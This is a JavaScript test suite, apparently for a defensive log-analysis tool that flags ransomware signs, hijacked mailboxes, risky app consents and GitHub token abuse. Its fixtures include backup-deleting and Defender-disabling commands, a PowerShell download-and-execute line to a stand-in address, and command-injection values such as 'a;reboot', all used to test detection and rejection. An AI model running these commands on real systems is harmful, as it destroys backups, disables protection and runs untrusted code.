  assert.deepEqual(commandsFor('disable', 'system:serviceaccount:a;b:c', k8s), []);
  for (const bad of ['999.1.1.1', '1.2.3', '1.2.3.4.', '1.2.3.4;id', 'example.com', 'deploy']) assert.deepEqual(commandsFor('block', bad, linux), [], bad);
  assert.equal(commandsFor('block', '2001:db8::1', linux).length, 1);
  assert.deepEqual(commandsFor('disable', 'root', linux), [], 'never offers to lock root');
});

test('priority review lists and navigates only undecided high and critical findings', () => {
  const findings = [
    { id: 'a', severity: 4, title: 'Alice' },
    { id: 'b', severity: 3, title: 'Bob' },
    { id: 'c', severity: 2, title: 'Alice' },
    { id: 'd', severity: 4, title: 'Alice' },
    { id: 'e', severity: 3, title: 'Alice' },
    { id: 'f', severity: 0, title: 'Alice' }
  ];
  const verdicts = { d: 'confirmed', e: 'benign' };
  assert.deepEqual(filterFindings(findings, verdicts, 'priority').map(f => f.id), ['a', 'b']);
  assert.deepEqual(filterFindings(findings, verdicts, 'priority', 'Alice').map(f => f.id), ['a']);
  assert.equal(stepFinding(findings, verdicts, 'priority', 'a', 1).id, 'b');
  verdicts.a = 'benign';
  assert.deepEqual(findingNavigation(findings, verdicts, 'priority', 'a'), { count: 1, position: 0, previous: 'b', next: 'b' });
  verdicts.b = 'confirmed';
  assert.equal(stepFinding(findings, verdicts, 'priority', 'b', 1), null);
  assert.equal(filterFindings(findings, verdicts, 'pending').length, 2);
});

test('finding verdict filters preserve findings and navigate only visible results', () => {
  const findings = ['a','b','c','d'].map(id => ({ id })), verdicts = { b: 'benign', c: 'confirmed' };
  assert.deepEqual(filterFindings(findings, verdicts, 'all'), findings);
  assert.deepEqual(filterFindings(findings, verdicts, 'pending').map(f => f.id), ['a','d']);
  assert.deepEqual(filterFindings(findings, verdicts, 'confirmed').map(f => f.id), ['c']);
  assert.deepEqual(filterFindings(findings, verdicts, 'benign').map(f => f.id), ['b']);
  assert.equal(stepFinding(findings, verdicts, 'pending', 'a', 1).id, 'd');
  assert.equal(stepFinding(findings, verdicts, 'pending', 'd', 1).id, 'a');
  assert.equal(stepFinding(findings, verdicts, 'pending', 'b', -1).id, 'a');
  verdicts.a = 'benign'; // A just-reviewed finding falls out of Unreviewed.
  assert.equal(stepFinding(findings, verdicts, 'pending', 'a', 1).id, 'd');
  verdicts.d = 'confirmed';
  assert.equal(stepFinding(findings, verdicts, 'pending', 'a', 1), null);
});

import { decodePowerShell, lookupText } from '../js/rules.js';
const proc = (cmd, user = 'pat', min = 0) => `2026-12-21T12:${String(min).padStart(2, '0')}:00+00:00 PC-1 EventID=4688 SubjectUserName=${user} CommandLine="${cmd}"`;
const utf16 = s => Buffer.from(s, 'utf16le').toString('base64');
test('ransomware signs: deleted backups, weakened antivirus, hidden PowerShell and scheduled tasks', () => {
  const hits = cmd => analyze(proc(cmd)).findings.map(f => f.rule.id).filter(id => ['recovery-off', 'defender-off', 'hidden-powershell', 'new-task'].includes(id));
  for (const [id, bad, harmless] of [
    ['recovery-off', ['vssadmin delete shadows /all', 'C:\\Windows\\System32\\vssadmin.exe Delete Shadows /for=C:', 'wmic shadowcopy delete', 'wbadmin delete catalog -quiet', 'bcdedit /set {default} recoveryenabled No', "powershell Get-WmiObject Win32_ShadowCopy | Remove-WmiObject"],
      ['vssadmin list shadows', 'wbadmin start backup -backupTarget:E:', 'bcdedit /enum', 'bcdedit /set {default} recoveryenabled yes', 'wmic shadowcopy list']],
    ['defender-off', ['powershell Set-MpPreference -DisableRealtimeMonitoring $true', 'powershell Add-MpPreference -ExclusionPath C:\\x', 'sc stop WinDefend', 'sc config WinDefend start= disabled'],
      ['powershell Get-MpPreference', 'powershell Set-MpPreference -DisableRealtimeMonitoring $false', 'sc query WinDefend', 'sc stop Spooler']],
    ['hidden-powershell', [`powershell -enc ${utf16('Get-Date; whoami')}`, `pwsh.exe -NoP -EncodedCommand ${utf16('Get-Process | Out-Null')}`, "powershell IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.1/a')"],
      ['powershell -File C:\\scripts\\backup.ps1', 'powershell -ExecutionPolicy Bypass -File install-everything.ps1', 'powershell Invoke-WebRequest https://example.com/file.zip -OutFile f.zip']],
    ['new-task', ['schtasks /create /tn Update /tr C:\\a.exe /sc daily', 'powershell Register-ScheduledTask -TaskName Update'], ['schtasks /query', 'schtasks /run /tn Backup', 'powershell Get-ScheduledTask']]
  ]) {
    for (const c of bad) assert.deepEqual(hits(c), [id], c);
    for (const c of harmless) assert.deepEqual(hits(c), [], c);
  }
  // What a hidden command does is checked too, and odd input is left alone.
  assert.deepEqual(hits(`powershell -e ${utf16('vssadmin delete shadows /all')}`).sort(), ['hidden-powershell', 'recovery-off']);
  assert.equal(decodePowerShell(`powershell -ec ${utf16('whoami /all')}`), 'whoami /all');
  for (const odd of ['', undefined, 'powershell -enc AAAA', `powershell -enc ${Buffer.from('plain ascii, not utf-16').toString('base64')}`, 'powershell -enc ' + 'A'.repeat(64)]) assert.equal(decodePowerShell(odd), null);
  // Event Viewer's XML works as well.
  const xml = prepare(winEvent(4688, 5, { SubjectUserName: 'pat', TargetUserName: '-', CommandLine: 'vssadmin.exe delete shadows /all' }));
  assert.equal(analyze(xml.text).findings[0].id, 'recovery-off:pat');
});
test('ransomware case: one storyline, the first step is to disconnect, and task names stay safe', () => {
  const c = caseOf('ransomware'), a = shortAnswer(c), s = c.storylines[0];
  assert.equal(c.storylines.length, 1); assert.equal(s.src, '203.0.113.170');
  assert.ok(!c.findings.some(f => f.key === 'it.admin'), 'listing restore copies is harmless');
  assert.match(narrate(s).map(p => p.text).join('\n'), /Decoded, it says: `IEX .*198\.51\.100\.77\/update\.ps1/);
  assert.match(a.next[0], /^Disconnect FRONTDESK-PC from the network/);
  assert.ok(responsePlan(s).some(p => p.commands.some(x => x.text === 'Unregister-ScheduledTask -TaskName OneDriveSync')));
  assert.deepEqual(commandsFor('task', 'a;reboot', [{ parser: 'windows', fields: {} }]), []);
  // Without a login to tie it to, deleted backups still come first.
  const alone = analyze(proc('vssadmin delete shadows /all')), b = shortAnswer({ ...alone });
  assert.equal(b.level, 'high'); assert.match(b.title, /could be ransomware/); assert.match(b.next[0], /disconnect PC-1/);
  assert.notEqual(shortAnswer({ ...alone, verdicts: { 'recovery-off:pat': 'benign' } }).level, 'high');
});

const m365 = (Operation, extra = {}) => JSON.stringify({ CreationTime: '2026-12-16T13:55:41', Operation, Workload: 'Exchange', UserId: 'pat@corp.example', ClientIP: '203.0.113.9:51234', ResultStatus: 'True', ...extra });
const rule = (params, extra) => m365('New-InboxRule', { Parameters: Object.entries(params).map(([Name, Value]) => ({ Name, Value })), ...extra });
test('Microsoft 365 records: UTC times, addresses with ports, sign-ins and changes', () => {
  let e = one(m365('UserLoggedIn', { ResultStatus: 'Success' }));
  assert.deepEqual([e.type, e.user, e.src, e.time.clock, e.time.time], ['Successful login', 'pat@corp.example', '203.0.113.9', 'abs', Date.UTC(2026, 11, 16, 13, 55, 41)]);
  for (const [ClientIP, src] of [['[2001:db8::1]:443', '2001:db8::1'], ['::ffff:203.0.113.9', '203.0.113.9'], ['2001:db8::1', '2001:db8::1'], [null, undefined]]) assert.equal(one(m365('UserLoggedIn', { ClientIP })).src, src);
  assert.equal(one(m365('UserLoginFailed', { LogonError: 'InvalidUserNameOrPassword' })).outcome, 'failure');
  assert.equal(one(m365('UserLoginFailed', { LogonError: 'UserStrongAuthClientAuthNRequiredInterrupt' })).outcome, null, 'an MFA prompt is not a wrong password');
  e = one(m365('FileDownloaded', { SourceRelativeUrl: 'Shared Documents', SourceFileName: 'a.xlsx' }));
  assert.deepEqual([e.type, e.fields.path], ['File accessed', 'Shared Documents/a.xlsx']);
  assert.equal(one(m365('User registered security info.')).type, 'MFA device registered');
  assert.equal(one(m365('Set-Mailbox', { Parameters: [{ Name: 'Languages', Value: 'en-US' }] })).type, 'Microsoft 365 activity');
  for (const odd of [{ Parameters: 'x' }, { Parameters: [null, 3] }, { CreationTime: 'never' }, { UserId: null }]) assert.ok(describeEvent(one(m365('New-InboxRule', odd))).length > 15);
});
test('mail rules: outside forwarding and hiding fire, everyday rules do not', () => {
  const hits = (params, extra) => ids(analyze(rule(params, extra))).filter(id => id.startsWith('mail-'));
  assert.deepEqual(hits({ ForwardTo: 'x@evil.example' }), ['mail-forward']);
  assert.deepEqual(hits({ RedirectTo: '"X" [SMTP:x@evil.example]' }), ['mail-forward']);
  assert.deepEqual(hits({ MoveToFolder: ':\\RSS Feeds' }), ['mail-hide']);
  assert.deepEqual(hits({ DeleteMessage: 'True', SubjectContainsWords: 'invoice' }), ['mail-hide']);
  assert.deepEqual(ids(analyze(m365('Set-Mailbox', { Parameters: [{ Name: 'ForwardingSmtpAddress', Value: 'smtp:x@evil.example' }] }))).filter(i => i.startsWith('mail-')), ['mail-forward']);
  for (const harmless of [{ ForwardTo: 'boss@CORP.example' }, { MoveToFolder: 'Security', From: 'alerts@corp.example' }, { DeleteMessage: 'True', SubjectContainsWords: 'newsletter' }, { MoveToFolder: 'Archive' }, { DeleteMessage: 'False', SubjectContainsWords: 'invoice' }]) assert.deepEqual(hits(harmless), [], JSON.stringify(harmless));
  assert.deepEqual(hits({ ForwardTo: 'x@evil.example' }, { ResultStatus: 'False' }), [], 'a refused change is not a change');
});
test('Microsoft 365 audit CSV: records are unpacked and odd rows are kept', () => {
  const json = rule({ Name: 'a "quoted", rule', ForwardTo: 'x@evil.example' }), cell = `"${json.replaceAll('"', '""')}"`;
  for (const [head, row] of [['CreationDate,UserIds,Operations,AuditData', `12/16/2026,pat,New-InboxRule,${cell}`], ['"RecordId","AuditData","AssociatedAdminUnits"', `"1",${cell},""`]]) {
    const out = prepare(`${head}\r\n${row}\r\nbroken row\r\n`);
    assert.equal(out.text.split('\n')[0], json);
    const parsed = parseLogs(out.text);
    assert.equal(parsed.events.length, 1); assert.equal(parsed.unparsed.length, 1);
    assert.match(parsed.unparsed[0].raw, /unread audit CSV record "broken row"$/); assert.match(out.note, /2 records/);
  }
  const plain = 'time,AuditDataset\n1,2'; assert.equal(prepare(plain).text, plain);
});
test('hijacked email case: one story, safe commands and nothing private left after redaction', () => {
  const c = caseOf('email'), a = shortAnswer(c), s = c.storylines[0], who = 'maria.lopez@maplecourt.example';
  assert.equal(c.storylines.length, 1); assert.equal(s.src, '203.0.113.88');
  for (const id of ['mfa-registered', 'mail-hide', 'mail-forward', 'sensitive-data']) assert.ok(s.findings.some(f => f.rule.id === id), id);
  assert.ok(!c.findings.some(f => /^mail-/.test(f.rule.id) && f.key !== who), 'the two everyday rules are left alone');
  assert.match(a.next[0], /Block 203\.0\.113\.88 in Microsoft Entra/);
  const commands = responsePlan(s).flatMap(p => p.commands.map(x => x.text)).join('\n');
  assert.match(commands, new RegExp(`Revoke-MgUserSignInSession -UserId ${who}`)); assert.match(commands, /Get-InboxRule/);
  assert.deepEqual(commandsFor('mailrules', 'a@b.example;reboot', [{ parser: 'json', fields: { service: 'microsoft365' } }]), []);
  assert.ok(!narrate(s).some(p => p.caveat && /Exfiltration/.test(p.text)), 'forwarded email did leave');
  const hidden = makeRedactor(c.events, c.lines), text = c.lines.map(l => hidden(l.raw)).join('\n');
  assert.ok(!/accounts\.maplecourt@|maria\.lopez@/.test(text));
  assert.ok(extractIndicators(c.findings, {}).accounts.includes('accounts.maplecourt@mailbox.example'));
});

// Microsoft Entra: sign-in and audit records as Microsoft Graph lists them.
const entraSign = (errorCode, extra = {}) => ({ createdDateTime: '2026-12-22T03:15:02Z', userDisplayName: 'Pat Doe', userPrincipalName: 'pat@corp.example', appDisplayName: 'Azure Portal', ipAddress: '203.0.113.9', status: { errorCode, failureReason: 'x', additionalDetails: null }, ...extra });
const entraAudit = (activityDisplayName, extra = {}) => ({ activityDateTime: '2026-12-22T03:19:48Z', activityDisplayName, result: 'success', initiatedBy: { user: { displayName: 'Pat Doe', userPrincipalName: 'pat@corp.example', ipAddress: '203.0.113.9' } }, targetResources: [], ...extra });
const consent = (scope, extra = {}, type = 'Principal') => entraAudit('Consent to application', { targetResources: [{ type: 'ServicePrincipal', displayName: 'Some App', modifiedProperties: [{ displayName: 'ConsentAction.Permissions', oldValue: null, newValue: `"[] => [[Id: a, ConsentType: ${type}, Scope: ${scope}, CreatedDateTime: , LastModifiedDateTime ]]; "` }] }], ...extra });
const J = JSON.stringify;
test('Microsoft Entra records: only a wrong password counts as a failed login', () => {
  const kind = (code, details) => { const e = one(J(entraSign(code, details && { status: { errorCode: code, additionalDetails: details } }))); return [e.type, e.outcome]; };
  assert.deepEqual(kind(0), ['Successful login', 'success']); assert.deepEqual(kind(50126), ['Failed login', 'failure']);
  assert.deepEqual(kind(50074), ['Authentication', null], 'asked for MFA'); assert.deepEqual(kind(53003), ['Sign-in blocked by policy', null]);
  assert.deepEqual(kind(500121, 'MFA denied; user declined the authentication'), ['Sign-in prompt refused', null]); assert.deepEqual(kind(500121, 'MFA required'), ['Authentication', null]);
  const e = one(J(entraSign(0))); assert.deepEqual([e.user, e.src, e.time.clock, e.time.time], ['pat@corp.example', '203.0.113.9', 'abs', Date.UTC(2026, 11, 22, 3, 15, 2)]);
  assert.equal(one(J({ time: '2026-12-22T03:15:04Z', category: 'SignInLogs', properties: entraSign(50126) })).type, 'Failed login', 'Azure Monitor wraps the same record');
  const role = one(J(entraAudit('Add member to role', { targetResources: [{ type: 'User', userPrincipalName: 'kim@corp.example', modifiedProperties: [{ displayName: 'Role.DisplayName', newValue: '"Global Administrator"' }] }] })));
  assert.deepEqual([role.type, role.fields.target, role.fields.group], ['Policy attached', 'kim@corp.example', 'Global Administrator']);
  assert.equal(one(J(entraAudit('User registered security info'))).type, 'MFA device registered');
  assert.equal(one(J(entraAudit('Add user', { result: 'failure' }))).type, 'Microsoft 365 activity', 'a refused change is not a change');
  for (const odd of [{ targetResources: 'x' }, { targetResources: [null, 3, { modifiedProperties: [null] }] }, { initiatedBy: null }, { activityDateTime: 'never' }]) for (const a of ['Consent to application', 'Add member to role', 'Add user']) assert.ok(describeEvent(one(J(entraAudit(a, odd)))).length > 15);
  for (const odd of [{ status: {} }, { ipAddress: null }, { createdDateTime: 'never' }]) assert.ok(describeEvent(one(J(entraSign(50126, odd)))).length > 15);
  const graph = prepare(J({ '@odata.context': 'https://graph.example/x', value: [entraSign(0), entraSign(50126)] })); assert.equal(graph.converted, 2); assert.deepEqual(graph.text.split('\n').map(l => one(l).type), ['Successful login', 'Failed login']);
});
test('an app given access to email fires; a calendar app, a refused consent and an old grant do not', () => {
  const hit = c => analyze(J(c)).findings.find(f => f.rule.id === 'app-consent');
  assert.match(hit(consent('Mail.Read offline_access')).summary, /read email/); assert.equal(hit(consent('User.Read Files.ReadWrite.All')).severity, 3);
  assert.equal(hit(consent('Mail.Send', {}, 'AllPrincipals')).severity, 4, 'for the whole company');
  for (const scope of ['User.Read openid profile email offline_access', 'Calendars.Read', 'Files.Read.Selected', 'Directory.Read.All']) assert.ok(!hit(consent(scope)), scope);
  assert.ok(!hit(consent('Mail.Read', { result: 'failure' })));
  const removed = consent('User.Read'); removed.targetResources[0].modifiedProperties[0].newValue = '"[[Scope: Mail.Read, CreatedDateTime: ]] => [[Scope: User.Read, CreatedDateTime: ]]; "'; assert.ok(!hit(removed), 'only the new permissions count');
  const deny = m => entraSign(500121, { createdDateTime: `2026-12-22T03:1${m}:00Z`, status: { errorCode: 500121, additionalDetails: 'MFA denied; user declined the authentication' } });
  assert.ok(analyze([deny(1), deny(2), deny(3)].map(x => J(x)).join('\n')).findings.some(f => f.rule.id === 'mfa-prompts'), 'refused Microsoft prompts count too');
});
test('the app that stayed: the plan removes the app, not only the password', () => {
  const c = caseOf('app'), s = c.storylines[0], a = shortAnswer(c);
  assert.equal(c.storylines.length, 1); assert.equal(s.src, '203.0.113.64'); assert.match(a.title, /break-in/); assert.match(a.next[2], /Remove the app "PDF Toolbox Pro"/);
  assert.deepEqual(c.findings.filter(f => f.rule.id === 'app-consent').map(f => f.key), ['theo.marsh@birchwood.example'], 'the calendar app is left alone');
  assert.ok(!narrate(s).some(p => p.caveat && /Persistence/.test(p.text)), 'the app is a way back in');
  assert.match(responsePlan(s).flatMap(p => p.commands.map(x => x.text)).join('\n'), /Get-MgUserOauth2PermissionGrant -UserId theo\.marsh@birchwood\.example/);
  const hidden = makeRedactor(c.events, c.lines); assert.ok(!/theo\.marsh|Theo Marsh|it\.admin@/.test(c.lines.map(l => hidden(l.raw)).join('\n')));
});

// Google Workspace audit activity, as the Admin SDK Reports API lists it.
const googleEvent = (name, p = {}, type = 'x') => ({ type, name, parameters: Object.entries(p).map(([k, v]) => ({ name: k, [Array.isArray(v) ? 'multiValue' : 'value']: v })) });
const google = (app, events, extra = {}, minute = 0) => ({ kind: 'admin#reports#activity', id: { time: `2026-12-22T03:${String(minute).padStart(2, '0')}:00.000Z`, uniqueQualifier: '1', applicationName: app }, actor: { email: 'pat@corp.example' }, ipAddress: '203.0.113.9', events: [events].flat(), ...extra });
const googleRules = (...list) => analyze(list.map(x => J(x)).join('\n')).findings.map(f => f.rule.id);
test('Google Workspace records: sign-ins, and a second check is not a wrong password', () => {
  const kind = (app, name, p) => { const e = one(J(google(app, googleEvent(name, p)))); return [e.type, e.outcome]; };
  assert.deepEqual(kind('login', 'login_success'), ['Successful login', 'success']); assert.deepEqual(kind('login', 'login_failure'), ['Failed login', 'failure']);
  assert.deepEqual(kind('login', 'login_challenge'), ['Authentication', null]); assert.equal(kind('chat', 'download')[0], 'Google Workspace activity', 'only the Drive meaning is known');
  assert.equal(kind('login', 'constructor')[0], 'Google Workspace activity');
  const e = one(J(google('login', googleEvent('login_success'), { networkInfo: { regionCode: 'NO' } }))); assert.deepEqual([e.user, e.src, e.fields.place, e.time.clock, e.time.time], ['pat@corp.example', '203.0.113.9', 'Norway', 'abs', Date.UTC(2026, 11, 22, 3)]);
  const off = one(J(google('admin', googleEvent('TURN_OFF_2_STEP_VERIFICATION', { USER_EMAIL: 'kim@corp.example' })))); assert.deepEqual([off.user, off.fields.by], ['kim@corp.example', 'pat@corp.example'], 'about the person, not the administrator');
  for (const odd of [{ actor: null }, { events: [null, 3, { name: {} }, { name: 'authorize', parameters: [null, { name: 'scope', multiValue: [null, {}] }] }] }, { id: { applicationName: 'token', time: 'never' } }, { events: [] }, { networkInfo: { regionCode: 7 } }, { ipAddress: null }])
    for (const app of ['login', 'token', 'admin', 'drive']) { const x = google(app, googleEvent('authorize'), odd); if (one(J(x)).type !== 'Other') assert.ok(describeEvent(one(J(x))).length > 10); assert.doesNotThrow(() => googleRules(x)); }
});
test('a Google Workspace list is split into one event per line, however it is laid out', () => {
  const list = { kind: 'admin#reports#activities', etag: '"a\\"b"', nextPageToken: 'x', items: [google('login', googleEvent('login_success')), google('drive', [googleEvent('view', { doc_title: 'A' }), googleEvent('download', { doc_title: 'B' })])] };
  for (const text of [J(list), JSON.stringify(list, null, 2), J(list.items)]) { const p = prepare(text); assert.equal(p.converted, 3); assert.deepEqual(parseLogs(p.text).events.map(e => e.fields.path), [undefined, 'A', 'B']); }
  assert.equal(prepare(J({ kind: 'admin#reports#activities', etag: 'x' })).converted, 0, 'an empty list');
});
test('Google Workspace: weaker sign-in, forwarding and app access fire; the harmless versions do not', () => {
  const to = a => google('login', googleEvent('email_forwarding_out_of_domain', { email_forwarding_destination_address: a })), app = (...scope) => google('token', googleEvent('authorize', { app_name: 'Some App', scope })), auth = 'https://www.googleapis.com/auth/';
  assert.deepEqual(googleRules(google('login', googleEvent('2sv_disable'))), ['mfa-off']); assert.deepEqual(googleRules(google('login', googleEvent('2sv_enroll'))), []);
  assert.deepEqual(googleRules(to('x@evil.example')), ['mail-forward']); assert.deepEqual(googleRules(to('kim@corp.example')), []);
  for (const s of ['https://mail.google.com/', auth + 'gmail.readonly', auth + 'gmail.settings.basic', auth + 'drive', auth + 'admin.directory.user']) assert.deepEqual(googleRules(app(s)), ['app-consent'], s);
  assert.deepEqual(googleRules(app('openid', auth + 'userinfo.email', auth + 'calendar', auth + 'drive.file', auth + 'admin.directory.user.readonly', auth + 'gmail.labels', 'https://evil.example/auth/drive')), []);
  assert.deepEqual(googleRules(google('admin', googleEvent('ASSIGN_ROLE', { ROLE_NAME: '_SEED_ADMIN_ROLE', USER_EMAIL: 'kim@corp.example' }))), ['account-change']);
  assert.deepEqual(googleRules(google('admin', googleEvent('CHANGE_PASSWORD', { USER_EMAIL: 'kim@corp.example' }))), [], 'IT resetting a password is routine');
});
test('the pantry\'s treasurer: one story, and the plan removes what a new password leaves behind', () => {
  const c = caseOf('workspace'), s = c.storylines[0], a = shortAnswer(c), plan = responsePlan(s).map(p => p.text).join('\n');
  assert.equal(c.storylines.length, 1); assert.equal(s.src, '203.0.113.77'); assert.match(a.title, /break-in/);
  assert.deepEqual(c.findings.filter(f => ['mfa-off', 'mail-forward', 'app-consent', 'files-after-guess'].includes(f.rule.id)).map(f => f.key), Array(4).fill('lena.ortiz@harborpantry.example'), 'the calendar app is left alone');
  assert.match(plan, /Remove the app "Mail Backup Plus" in the Google Admin console/); assert.match(plan, /Delete the email rules and forwarding/); assert.match(plan, /Turn two-step sign-in back on/);
  assert.doesNotMatch(plan, /firewall|Microsoft|Disable or remove the account/);
  const hidden = makeRedactor(c.events, c.lines); assert.ok(!/lena\.ortiz|ledger\.copy|sam\.whitlock/.test(c.lines.map(l => hidden(l.raw)).join('\n')));
});

// GitHub organization audit records, as the JSON export writes them.
const hub = (action, extra = {}, minute = 0) => ({ '@timestamp': Date.UTC(2026, 11, 22, 3, minute), action, actor: 'pat', actor_ip: '203.0.113.9', created_at: Date.UTC(2026, 11, 22, 3, minute), org: 'corp', repo: 'corp/app', ...extra });
const clones = (n, extra = {}, gap = 1) => Array.from({ length: n }, (_, i) => hub('git.clone', { repo: `corp/r${i}`, repository_public: false, ...extra }, i * gap));
const hubRules = list => analyze(list.map(x => J(x)).join('\n')).findings.map(f => f.rule.id);
test('GitHub records: read with or without an address, and other JSON is left alone', () => {
  const kind = (...a) => one(J(hub(...a))).type;
  assert.equal(kind('repo.access', { visibility: 'public' }), 'Repository made public'); assert.equal(kind('repo.access', { visibility: 'internal' }), 'Repository made private');
  assert.equal(kind('repo.download_zip'), 'Repository copied'); assert.equal(kind('protected_branch.destroy'), 'GitHub protection removed'); assert.equal(kind('issues.opened'), 'GitHub activity');
  assert.equal(kind('public_key.create', { read_only: 'true' }), 'Repository key added'); assert.equal(kind('public_key.create', { repo: undefined }), 'GitHub activity', 'a key on a person\'s own account');
  const e = one(J(hub('git.clone', { actor_ip: undefined }))); assert.deepEqual([e.src, e.user, e.time.clock, e.time.time], [undefined, 'pat', 'abs', Date.UTC(2026, 11, 22, 3)]);
  const file = prepare(J([hub('repo.create'), hub('git.clone')])); assert.equal(file.converted, 2);
  assert.notEqual(one(J({ '@timestamp': '2026-12-22T03:00:00Z', action: 'user.login', user: 'pat', outcome: 'success' })).type, 'GitHub activity');
  for (const odd of [{ actor: null }, { repo: null }, { actor: {} }, { visibility: {} }, { '@timestamp': 'never', created_at: null }, { name: [] }]) for (const a of ['repo.access', 'git.clone', 'protected_branch.destroy', 'public_key.create', 'org.update_member']) {
    const x = one(J(hub(a, odd))); assert.ok(describeEvent(x).length > 15); assert.doesNotThrow(() => hubRules([hub(a, odd)]));
  }
});
test('GitHub: copying many private repositories fires; a robot, public code, a few or a slow day do not', () => {
  assert.ok(hubRules(clones(5)).includes('repo-copied'));
  for (const quiet of [clones(4), clones(9, { actor: 'build[bot]' }), clones(9, { actor_is_bot: true }), clones(9, { repository_public: true }), clones(9, { repo: 'corp/app' }), clones(9, {}, 6)]) assert.ok(!hubRules(quiet).includes('repo-copied'));
});
test('GitHub: public code, removed protection, new keys and new owners fire; the harmless direction does not', () => {
  assert.deepEqual(hubRules([hub('repo.access', { visibility: 'public' })]), ['repo-public']); assert.deepEqual(hubRules([hub('repo.access', { visibility: 'private' })]), []);
  assert.deepEqual(hubRules([hub('repository_ruleset.destroy')]), ['repo-guard-off']); assert.deepEqual(hubRules([hub('protected_branch.create')]), []);
  assert.deepEqual(hubRules([hub('public_key.create')]), ['repo-key']); assert.deepEqual(hubRules([hub('public_key.delete')]), []);
  assert.deepEqual(hubRules([hub('org.update_member', { user: 'kim', permission: 'admin', old_permission: 'read' })]), ['account-change']); assert.deepEqual(hubRules([hub('org.update_member', { user: 'kim', permission: 'read', old_permission: 'admin' })]), []);
  const open = analyze([hub('repo.access', { visibility: 'public' }), hub('protected_branch.destroy', {}, 1)].map(x => J(x)).join('\n'));
  assert.doesNotMatch(shortAnswer(open).title, /break-in/, 'sharing a project on purpose looks like this too');
});
test('the leaked token: one story, and the plan covers what canceling the token leaves behind', () => {
  const c = caseOf('github'), s = c.storylines[0], a = shortAnswer(c), plan = responsePlan(s).map(p => p.text).join('\n');
  assert.equal(c.storylines.length, 1); assert.equal(s.src, '203.0.113.140'); assert.match(a.title, /break-in/); assert.match(a.next[1], /Delete the key "ci-mirror"/);
  assert.deepEqual(c.findings.map(f => f.rule.id).sort(), ['repo-copied', 'repo-guard-off', 'repo-key', 'repo-public'], 'the build robot is left alone');
  assert.match(c.findings.find(f => f.rule.id === 'repo-copied').title, /6 private/); assert.match(c.findings.find(f => f.rule.id === 'repo-public').summary, /6\.5 h/);
  assert.doesNotMatch(plan, /Make .* private again|firewall/, 'it was already closed, and an address block does nothing here');
  const hidden = makeRedactor(c.events, c.lines); assert.ok(!/noor-h|ann-lead/.test(c.lines.map(l => hidden(l.raw)).join('\n')));
});

// A sign-in at a place on the map. `where` is [address, city, country, latitude, longitude].
const DENVER = ['192.0.2.40', 'Denver', 'US', 39.74, -104.98], CHICAGO = ['198.51.100.23', 'Chicago', 'US', 41.88, -87.63], PUEBLO = ['198.51.100.90', 'Pueblo', 'US', 38.25, -104.61], OSLO = ['203.0.113.88', 'Oslo', 'NO', 59.91, 10.75];
const signAt = (clock, [ipAddress, city, countryOrRegion, latitude, longitude], user = 'pat', extra = {}) => J(entraSign(0, { createdDateTime: `2026-12-22T${clock}:00Z`, userPrincipalName: `${user}@corp.example`, ipAddress, location: { city, countryOrRegion, geoCoordinates: { latitude, longitude } }, ...extra }));
const travel = (...rows) => analyze(rows.join('\n')).findings.filter(f => f.rule.id === 'impossible-travel');
test('two far-apart sign-ins fire only when nobody could travel that fast', () => {
  const [hit] = travel(signAt('09:00', DENVER), signAt('10:00', DENVER), signAt('10:45', OSLO));
  assert.equal(hit.key, 'pat@corp.example'); assert.deepEqual(hit.srcs, ['203.0.113.88'], 'the address used least is the odd one'); assert.equal(hit.confidence, 'medium');
  assert.match(hit.title, /Denver, United States and Oslo, Norway$/); assert.match(hit.summary, /^7,[56]00 km apart, 45 min between them\.$/); assert.equal(hit.evidence.length, 2);
  assert.deepEqual(travel(signAt('09:00', OSLO), signAt('09:30', DENVER), signAt('10:00', DENVER))[0].srcs, ['203.0.113.88'], 'the odd one can come first');
  assert.equal(travel(signAt('09:00', DENVER), signAt('12:00', CHICAGO)).length, 0, 'a normal flight');
  assert.equal(travel(signAt('09:00', DENVER), signAt('09:05', PUEBLO)).length, 0, 'close enough to be a wrong guess about the address');
  assert.equal(travel(signAt('09:00', DENVER), signAt('09:05', OSLO, 'kim')).length, 0, 'two people');
  assert.equal(travel(signAt('09:00', DENVER), signAt('09:05', [DENVER[0], ...OSLO.slice(1)])).length, 0, 'one address whose position was corrected');
  assert.equal(travel(signAt('09:00', DENVER), signAt('09:05', OSLO, 'pat', { status: { errorCode: 50126 } })).length, 0, 'a wrong password is not a sign-in');
  for (const [lat, lon] of [[0, 0], [null, null], ['', ''], [undefined, 5], [999, 5], [{}, []]]) assert.equal(travel(signAt('09:00', DENVER), signAt('09:05', [OSLO[0], 'Oslo', 'NO', lat, lon])).length, 0, 'no usable position');
});
test('far sign-ins need UTC-comparable times rather than matching printed local dates', () => {
  const geo = (clock, [ip, city_name, country_iso_code, lat, lon]) => J({ '@timestamp': clock, event: { action: 'login', outcome: 'success' }, user: { name: 'pat' }, source: { ip, geo: { city_name, country_iso_code, location: { lat, lon } } } });
  for (const clocks of [
    ['Dec 22 09:00:00', '2000-12-22T09:05:00'],
    ['2026-12-22T09:00:00', '2026-12-22T09:05:00'],
    ['Dec 22 09:00:00', 'Dec 22 09:05:00'],
    ['2026-12-22T09:00:00Z', '2026-12-22T09:05:00'],
    ['unknown', '2026-12-22T09:05:00Z']
  ]) {
    const c = analyze([geo(clocks[0], DENVER), geo(clocks[1], OSLO)].join('\n'));
    assert.equal(c.events.length, 2); assert.ok(c.events.every(e => e.type === 'Successful login'));
    assert.equal(c.findings.filter(f => f.rule.id === 'impossible-travel').length, 0, clocks.join(' / '));
  }
  const rows = [geo('2026-12-22T02:00:00-07:00', DENVER), geo('2026-12-22T10:45:00+01:00', OSLO)];
  const hit = travel(...rows)[0]; assert.deepEqual(hit.evidence.map(e => e.n), [1, 2]); assert.match(hit.summary, /45 min between them/);
  const anchored = parseLogs([geo('Dec 22 09:00:00', DENVER), geo('2026-12-22T09:45:00Z', OSLO)].join('\n'), { syslogYear: 2026 });
  assert.ok(anchored.events.every(e => clockGroup(e.time) === 'abs'));
  assert.match(runRules(anchored.events, DEFAULTS).find(f => f.rule.id === 'impossible-travel').summary, /45 min/);
});
test('equal UTC sign-ins retain both review records without an arbitrary later attacker', () => {
  const rows = [signAt('09:00', DENVER), signAt('09:00', OSLO)];
  const get = rows => analyze(rows.join('\n'));
  for (const c of [get(rows), get([...rows].reverse())]) {
    const hit = c.findings.find(f => f.rule.id === 'impossible-travel');
    assert.deepEqual(hit.evidence.map(e => e.n), [1, 2]); assert.deepEqual(hit.triggerLines.slice().sort((a,b) => a-b), [1, 2]);
